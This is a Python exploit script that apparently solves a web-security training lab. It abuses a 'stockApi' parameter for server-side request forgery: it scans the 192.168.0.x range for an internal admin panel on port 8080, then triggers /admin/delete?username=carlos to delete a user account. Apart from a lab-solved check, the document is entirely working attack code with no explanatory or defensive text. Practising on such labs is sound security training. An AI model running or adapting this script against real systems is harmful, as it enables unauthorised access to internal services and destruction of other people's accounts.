import requests
import sys
import urllib3
import time

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def find_host(s, url):
    for i in range(1, 255):
        ip = f"192.168.0.{i}"
        print(f"\r[*] Trying host: {ip:<20}", end="", flush=True)
        data = {"stockApi": f"http://{ip}:8080/admin"}
        r = s.post(url + "/product/stock", data=data, verify=False, allow_redirects=False, timeout=5)
        if r.status_code == 200:
            print(f"\n[+] Found internal host at: http://{ip}:8080/admin")
            return ip
    return None       


def ssrf(s, url):
    ip = find_host(s, url)
    if not ip:
        print("[-] No internal host found")
        return False
    target = f"http://{ip}:8080/admin/delete?username=carlos"
    print(f"[*] Performing SSRF to delete user carlos via {target}")
    data = {"stockApi": target}
    r = s.post(url + "/product/stock", verify=False, data=data, allow_redirects=False, timeout=10)
    return r.status_code in (200, 302)

def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    ssrf(s, url)
    check_solved(s, url)

if __name__=="__main__":
    main()